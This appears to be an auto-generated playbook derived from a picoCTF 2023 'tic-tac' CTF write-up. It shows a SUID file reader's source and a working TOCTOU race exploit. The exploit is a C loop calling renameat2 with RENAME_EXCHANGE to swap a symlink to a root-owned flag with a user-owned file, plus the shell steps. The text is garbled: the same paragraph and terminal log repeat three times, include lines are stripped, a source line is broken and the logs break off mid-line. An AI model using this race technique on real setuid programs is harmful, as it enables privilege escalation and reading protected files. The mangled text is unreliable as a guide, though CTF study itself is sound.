# tic-tac

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-09194E590A9F2F4F`
> Repository: siunam321/CTF-Writeups
> Original path: picoCTF-2023/Binary-Exploitation/tic-tac/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/picoCTF-2023/Binary-Exploitation/tic-tac/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** 

## Description

Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for tic-tac and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Find the flag
- Find the flag (command 2)
- Find the flag (command 3)

## Tools

file

## Phases

### flag_recovery: Find the flag

In this challenge, we can SSH into the instance machine: Right off the bat, we see 3 files in the ctf-player home directory: flag.txt, src.cpp, txtreader. The txtreader executable has a SUID sticky bit, which will run the executable as the owner (root). src.cpp: This C++ source code is the compiled txtreader executable. In this source code, we can see something really interesting: As you can see, it *first open the file*, then check the file's status information and owner. If all checks are pass

```cpp
#include 
#include 
#include 
#include 

int main(int argc, char *argv[]) {
  if (argc != 2) {
    std::cerr " << std::endl;
    return 1;
  }

  std::string filename = argv[1];
  std::ifstream file(filename);
  struct stat statbuf;

  // Check the file's status information.
  if (stat(filename.c_str(), &statbuf) == -1) {
    std::cerr << "Error: Could not retrieve file information" << std::endl;
    return 1;
  }

  // Check the file's owner.
  if (statbuf.st_uid != getuid()) {
    std::cerr << "Error: you don't own this file" << std::endl;
    return 1;
  }

  // Read the contents of the file.
  if (file.is_open()) {
    std::string line;
    while (getline(file, line)) {
      std::cout << line << std::endl;
    }
  } else {
    std::cerr << "Error: Could not open file" << std::endl;
    return 1;
  }

  return 0;
}
```

**Expected:** ┌[siunam♥earth]-(~/ctf/picoCTF-2023)-[2023.03.28|22:15:45(HKT)]
└> ssh -p 56275 ctf-player@saturn.picoctf.net
[...]
ctf-player@saturn.picoctf.net's password: 
<REDACTED_SECRET>
ctf-player@pico-chall$ ls -lah
total 32K
drwxr-xr-x 1 ctf-player ctf-player  20 Mar 28 14:15 .
drwxr-xr-x 1 root       root        24 Mar 16 02:27 ..
drwx------ 2 ctf-player ctf-player  34 Mar 28 14:15 .cache
-rw-r--r-- 1 root       root        67 Mar 16 02:28 .profile
-rw------- 1 root       root        32 Mar 16 02:28 flag.txt
-rw-r--r-- 1 ctf-player ctf-player 912 Mar 16 01:30 src.cpp
-rwsr-xr-x 1 root       root       19K Mar 16 02:28 txtreader
...
std::string filename = argv[1];
std::ifstream file(filename);
[...]
// Check the file's status information.
[...]
// Check the file's owner.
[...]
// Read the contents of the file.
if (file.is_open()) {
    std::string line;
    while (getline(file, line)) {
      std::cout << line << std::endl;
    }
  } else {
    std::cerr << "Error: Could not open file" << std::endl;
    return 1;
  }
...
ctf-player@pico-chall$ ln -s flag.txt fakeflag.txt
ctf-player@pico-chall$ touch raceme.txt
ctf-player@pico-chall$ ls -lah
[...]
lrwxrwxrwx 1 ctf-player ctf-player   8 Mar

### flag_recovery: Find the flag (command 2)

In this challenge, we can SSH into the instance machine: Right off the bat, we see 3 files in the ctf-player home directory: flag.txt, src.cpp, txtreader. The txtreader executable has a SUID sticky bit, which will run the executable as the owner (root). src.cpp: This C++ source code is the compiled txtreader executable. In this source code, we can see something really interesting: As you can see, it *first open the file*, then check the file's status information and owner. If all checks are pass

```c
#define _GNU_SOURCE
#include 
#include 
#include 
#include 
#include 
#include 

int main(int argc, char *argv[]) {
  while (1) {
    syscall(SYS_renameat2, AT_FDCWD, argv[1], AT_FDCWD, argv[2], RENAME_EXCHANGE);
  }
  return 0;
}
```

**Expected:** ┌[siunam♥earth]-(~/ctf/picoCTF-2023)-[2023.03.28|22:15:45(HKT)]
└> ssh -p 56275 ctf-player@saturn.picoctf.net
[...]
ctf-player@saturn.picoctf.net's password: 
<REDACTED_SECRET>
ctf-player@pico-chall$ ls -lah
total 32K
drwxr-xr-x 1 ctf-player ctf-player  20 Mar 28 14:15 .
drwxr-xr-x 1 root       root        24 Mar 16 02:27 ..
drwx------ 2 ctf-player ctf-player  34 Mar 28 14:15 .cache
-rw-r--r-- 1 root       root        67 Mar 16 02:28 .profile
-rw------- 1 root       root        32 Mar 16 02:28 flag.txt
-rw-r--r-- 1 ctf-player ctf-player 912 Mar 16 01:30 src.cpp
-rwsr-xr-x 1 root       root       19K Mar 16 02:28 txtreader
...
std::string filename = argv[1];
std::ifstream file(filename);
[...]
// Check the file's status information.
[...]
// Check the file's owner.
[...]
// Read the contents of the file.
if (file.is_open()) {
    std::string line;
    while (getline(file, line)) {
      std::cout << line << std::endl;
    }
  } else {
    std::cerr << "Error: Could not open file" << std::endl;
    return 1;
  }
...
ctf-player@pico-chall$ ln -s flag.txt fakeflag.txt
ctf-player@pico-chall$ touch raceme.txt
ctf-player@pico-chall$ ls -lah
[...]
lrwxrwxrwx 1 ctf-player ctf-player   8 Mar

### flag_recovery: Find the flag (command 3)

In this challenge, we can SSH into the instance machine: Right off the bat, we see 3 files in the ctf-player home directory: flag.txt, src.cpp, txtreader. The txtreader executable has a SUID sticky bit, which will run the executable as the owner (root). src.cpp: This C++ source code is the compiled txtreader executable. In this source code, we can see something really interesting: As you can see, it *first open the file*, then check the file's status information and owner. If all checks are pass

```bash
ctf-player@pico-chall$ nano rename.c
ctf-player@pico-chall$ gcc rename.c -o rename
```

**Expected:** ┌[siunam♥earth]-(~/ctf/picoCTF-2023)-[2023.03.28|22:15:45(HKT)]
└> ssh -p 56275 ctf-player@saturn.picoctf.net
[...]
ctf-player@saturn.picoctf.net's password: 
<REDACTED_SECRET>
ctf-player@pico-chall$ ls -lah
total 32K
drwxr-xr-x 1 ctf-player ctf-player  20 Mar 28 14:15 .
drwxr-xr-x 1 root       root        24 Mar 16 02:27 ..
drwx------ 2 ctf-player ctf-player  34 Mar 28 14:15 .cache
-rw-r--r-- 1 root       root        67 Mar 16 02:28 .profile
-rw------- 1 root       root        32 Mar 16 02:28 flag.txt
-rw-r--r-- 1 ctf-player ctf-player 912 Mar 16 01:30 src.cpp
-rwsr-xr-x 1 root       root       19K Mar 16 02:28 txtreader
...
std::string filename = argv[1];
std::ifstream file(filename);
[...]
// Check the file's status information.
[...]
// Check the file's owner.
[...]
// Read the contents of the file.
if (file.is_open()) {
    std::string line;
    while (getline(file, line)) {
      std::cout << line << std::endl;
    }
  } else {
    std::cerr << "Error: Could not open file" << std::endl;
    return 1;
  }
...
ctf-player@pico-chall$ ln -s flag.txt fakeflag.txt
ctf-player@pico-chall$ touch raceme.txt
ctf-player@pico-chall$ ls -lah
[...]
lrwxrwxrwx 1 ctf-player ctf-player   8 Mar

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `picoCTF-2023/Binary-Exploitation/tic-tac/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/picoCTF-2023/Binary-Exploitation/tic-tac/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
